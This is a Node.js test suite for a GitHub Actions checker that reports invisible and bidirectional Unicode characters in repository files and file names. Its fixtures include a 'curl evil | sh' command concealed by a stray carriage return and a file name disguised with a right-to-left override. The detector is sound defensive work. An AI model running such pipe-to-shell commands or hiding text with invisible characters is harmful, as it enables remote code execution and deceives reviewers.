import { Buffer } from 'node:buffer'
import { execFileSync, spawnSync } from 'node:child_process'
import { mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import process from 'node:process'
import { performance } from 'node:perf_hooks'
import { fileURLToPath } from 'node:url'
import { after, describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { findInvisibleCharacters, findInvisibleInName } from '../../.github/actions/invisible-unicode/invisible-unicode.mjs'

const SCRIPT = fileURLToPath(new URL('../../.github/actions/invisible-unicode/check-invisible-unicode.mjs', import.meta.url))

const withNames = (codePoints) => codePoints.map((cp) => [`U+${cp.toString(16).toUpperCase().padStart(4, '0')}`, cp])

describe('findInvisibleCharacters', () => {
    for (const [codePoint, cp] of withNames([0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2066, 0x2067, 0x2068, 0x2069])) {
        it(`reports the bidi control ${codePoint}`, () => {
            assert.deepEqual(findInvisibleCharacters(`a${String.fromCodePoint(cp)}b`), [
                { line: 1, column: 2, codePoint },
            ])
        })
    }

    for (const [codePoint, cp] of withNames([
        0x200b, 0x200c, 0x200d, 0x2060, 0x2063, 0xfeff, 0x200e, 0x200f, 0x061c, 0x00ad, 0x034f, 0x3164, 0x115f, 0xffa0,
        0xfe0f, 0xe0001, 0xe0041, 0xe007f, 0xe0100, 0xe01ef, 0x2028, 0x2800, 0x0000, 0x0007, 0x001b,
    ])) {
        it(`reports the invisible character ${codePoint}`, () => {
            assert.deepEqual(findInvisibleCharacters(`a${String.fromCodePoint(cp)}b`), [
                { line: 1, column: 2, codePoint },
            ])
        })
    }

    it('reports astral code points with five hex digits', () => {
        assert.deepEqual(findInvisibleCharacters('\u{E0041}'), [{ line: 1, column: 1, codePoint: 'U+E0041' }])
    })

    it('reports a byte order mark at the start of the text', () => {
        assert.deepEqual(findInvisibleCharacters('\uFEFFexport const a = 1\n'), [
            { line: 1, column: 1, codePoint: 'U+FEFF' },
        ])
    })

    it('reports a carriage return that is not part of a line ending', () => {
        assert.deepEqual(findInvisibleCharacters('curl evil | sh\r# update deps\r\n'), [
            { line: 1, column: 15, codePoint: 'U+000D' },
        ])
    })

    it('reports a carriage return at the end of the text with no line feed after it', () => {
        assert.deepEqual(findInvisibleCharacters('a\r\ncurl evil | sh\r'), [
            { line: 2, column: 15, codePoint: 'U+000D' },
        ])
    })

    for (const text of [
        'plain ASCII\twith a tab\n',
        'a\r\nb\r\n',
        'a\r\nno final newline',
        '\n\n\n',
        'caf\u00E9',
        '\u0395\u03BB\u03BB\u03B7\u03BD\u03B9\u03BA\u03AC',
        '\u65E5\u672C\u8A9E',
        '\u05E2\u05D1\u05E8\u05D9\u05EA',
        '\u0627\u0644\u0639\u0631\u0628\u064A\u0629',
        'no-break\u00A0space',
        'emoji without selector \u{1F418} \u{1F9ED} \u{1F527}',
        'typography \u2014 \u2713 \u2192 \u2500',
    ]) {
        it(`accepts visible text: ${JSON.stringify(text)}`, () => {
            assert.deepEqual(findInvisibleCharacters(text), [])
        })
    }

    it('reports the line of a finding in multi-line text', () => {
        assert.deepEqual(findInvisibleCharacters('one\ntwo\nthr\u200Bee\n'), [
            { line: 3, column: 4, codePoint: 'U+200B' },
        ])
    })

    it('counts an astral character before a finding as one column', () => {
        assert.deepEqual(findInvisibleCharacters('\u{1F418}\u202E'), [{ line: 1, column: 2, codePoint: 'U+202E' }])
    })

    // Counting each column from the start of the line took about 12 s here, and the time grows with the square of
    // the line length.
    it('reports a line full of findings in linear time', () => {
        const start = performance.now()
        const findings = findInvisibleCharacters('\u{1F418}\u200B'.repeat(50000))
        assert.ok(performance.now() - start < 1000, `took ${performance.now() - start} ms`)
        assert.equal(findings.length, 50000)
        assert.deepEqual(findings.at(-1), { line: 1, column: 100000, codePoint: 'U+200B' })
    })

    it('reports every finding on a line in order', () => {
        assert.deepEqual(findInvisibleCharacters('a\u202Eb\u2066c'), [
            { line: 1, column: 2, codePoint: 'U+202E' },
            { line: 1, column: 4, codePoint: 'U+2066' },
        ])
    })
})

describe('findInvisibleInName', () => {
    for (const [codePoint, name] of [
        ['U+0009', 'a\tb.md'],
        ['U+000A', 'a\nb.md'],
        ['U+000D', 'a.md\r'],
        ['U+202E', 'rules\u202Edm.png'],
    ]) {
        it(`reports ${codePoint}, which file contents may contain`, () => {
            assert.deepEqual(findInvisibleInName(name), [codePoint])
        })
    }

    it('accepts a visible name', () => {
        assert.deepEqual(findInvisibleInName('docs/caf\u00E9 \u65E5\u672C.md'), [])
    })
})

describe('check-invisible-unicode.mjs', () => {
    const tempDirs = []
    const makeTempDir = () => {
        const dir = mkdtempSync(join(tmpdir(), 'invisible-unicode-'))
        tempDirs.push(dir)
        return dir
    }
    after(() => {
        for (const dir of tempDirs) rmSync(dir, { recursive: true, force: true })
    })

    const runCheck = (files, symlinks = {}, untracked = {}) => {
        const dir = makeTempDir()
        for (const [name, content] of Object.entries({ ...files, ...untracked }))
            writeFileSync(join(dir, name), content)
        for (const [name, target] of Object.entries(symlinks)) symlinkSync(target, join(dir, name))
        execFileSync('git', ['init', '--quiet'], { cwd: dir, stdio: 'ignore' })
        execFileSync('git', ['add', '--', ...Object.keys(files), ...Object.keys(symlinks)], { cwd: dir })
        return spawnSync(process.execPath, [SCRIPT], { cwd: dir, encoding: 'utf8' })
    }

    it('passes clean tracked files', () => {
        const { status, stdout } = runCheck({ 'CLAUDE.md': '# Rules\n' })
        assert.equal(status, 0)
        assert.ok(stdout.includes('No invisible Unicode characters in 1 tracked files'), stdout)
    })

    it('still scans a text file that contains a NUL byte', () => {
        const { status, stdout } = runCheck({ 'CLAUDE.md': 'Be helpful.\u202E\n\0' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=CLAUDE.md,line=1,col=12::U+202E'), stdout)
        assert.ok(stdout.includes('::error file=CLAUDE.md,line=2,col=1::U+0000'), stdout)
    })

    it('skips a tracked symlink to a folder', () => {
        const { status, stdout } = runCheck({ 'CLAUDE.md': '# Rules\n' }, { docs: '.' })
        assert.equal(status, 0)
        assert.ok(stdout.includes('No invisible Unicode characters in 2 tracked files'), stdout)
    })

    it('does not follow a symlink to a file that is not tracked', () => {
        const { status, stdout } = runCheck(
            { 'CLAUDE.md': '# Rules\n' },
            { link: 'notes.md' },
            { 'notes.md': '\u202E' },
        )
        assert.equal(status, 0, stdout)
    })

    it('reports an invisible character in a symlink target', () => {
        const { status, stdout } = runCheck({ 'CLAUDE.md': '# Rules\n' }, { link: 'rules\u202Edm.png' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=link::The symlink target contains U+202E. Change the target.'), stdout)
    })

    it('fails a UTF-16 file instead of reading it as UTF-8', () => {
        const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('a\u202Eb', 'utf16le')])
        const { status, stdout } = runCheck({ 'notes.md': utf16 })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=notes.md::The file is not valid UTF-8'), stdout)
        assert.ok(stdout.includes('If it is a binary file, add its extension to BINARY_EXTENSIONS'), stdout)
    })

    it('reports a UTF-8 byte order mark at the start of a file', () => {
        const { status, stdout } = runCheck({ 'app.ts': '\uFEFFexport const a = 1\n' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=app.ts,line=1,col=1::U+FEFF'), stdout)
    })

    it('reports a tab in a file name', () => {
        const { status, stdout } = runCheck({ 'a\tb.md': '' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::The file name contains U+0009. Rename the file.'), stdout)
    })

    it('skips binary files by extension', () => {
        assert.equal(runCheck({ 'icon.png': '\0\u202E' }).status, 0)
    })

    it('reports an invisible character in a file name, even with a binary extension', () => {
        const { status, stdout } = runCheck({ 'rules\u202Edm.png': '' })
        assert.equal(status, 1)
        assert.ok(
            stdout.includes('::error file=rules\u202Edm.png::The file name contains U+202E. Rename the file.'),
            stdout,
        )
    })

    it('escapes the file name in the annotation', () => {
        const { stdout } = runCheck({ 'a,b:c.md': '\u200B' })
        assert.ok(stdout.includes('::error file=a%2Cb%3Ac.md,line=1,col=1::U+200B'), stdout)
    })

    it('fails a tracked file that is missing from the checkout', () => {
        const dir = makeTempDir()
        writeFileSync(join(dir, 'CLAUDE.md'), '# Rules\n')
        execFileSync('git', ['init', '--quiet'], { cwd: dir, stdio: 'ignore' })
        execFileSync('git', ['add', '--', 'CLAUDE.md'], { cwd: dir })
        rmSync(join(dir, 'CLAUDE.md'))
        const { status, stdout } = spawnSync(process.execPath, [SCRIPT], { cwd: dir, encoding: 'utf8' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=CLAUDE.md::The tracked file is missing from the checkout'), stdout)
    })

    // Linux permits such a name. Decoded as UTF-8 it became `f\uFFFD.md`, a path that does not exist, and the file was
    // skipped unread. The name goes into the index directly, because macOS refuses to create the file.
    it('fails a file name that is not valid UTF-8', () => {
        const dir = makeTempDir()
        execFileSync('git', ['init', '--quiet'], { cwd: dir, stdio: 'ignore' })
        const blob = execFileSync('git', ['hash-object', '-w', '--stdin'], { cwd: dir, input: '\u202E' })
            .toString()
            .trim()
        execFileSync('git', ['update-index', '-z', '--index-info'], {
            cwd: dir,
            input: Buffer.concat([Buffer.from(`100644 ${blob}\tf`), Buffer.from([0xff]), Buffer.from('.md\0')]),
        })
        const { status, stdout } = spawnSync(process.execPath, [SCRIPT], { cwd: dir, encoding: 'utf8' })
        assert.equal(status, 1)
        assert.ok(stdout.includes('::error file=f\uFFFD.md::The file name is not valid UTF-8'), stdout)
    })

    // A tool error must fail the step, unlike `git grep` exit 128 inside a shell `if`.
    it('fails when the folder is not a git repository', () => {
        const dir = makeTempDir()
        const { status, stdout } = spawnSync(process.execPath, [SCRIPT], {
            cwd: dir,
            encoding: 'utf8',
            env: { ...process.env, GIT_CEILING_DIRECTORIES: dirname(dir) },
        })
        assert.equal(status, 1)
        assert.ok(!stdout.includes('No invisible Unicode characters'), stdout)
    })
})
